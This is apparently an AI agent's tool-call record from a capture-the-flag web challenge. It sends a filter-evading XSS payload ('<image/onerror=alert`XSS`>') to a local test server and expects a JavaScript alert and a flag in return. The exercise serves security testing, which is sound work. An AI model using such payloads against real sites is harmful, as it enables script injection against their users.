# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, expect success if alert('XSS') triggers in PhantomJS, flag output visible in response","directly_call_identifier":"test_image_tag_xss_payload","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":1,"delay-seconds":1,"https":"no","max-body-size":8192,"method":"GET","packet":"POST /page HTTP/1.1\r\nHost: 127.0.0.1:32781\r\nContent-Type: application/x-www-form-urlencoded\r\nUser-Agent: Mozilla/5.0\r\n\r\nsolution={{PATH}}","paths":"\u003cimage/onerror=alert%60XSS%60\u003e","redirect-times":0,"timeout":20}}
```

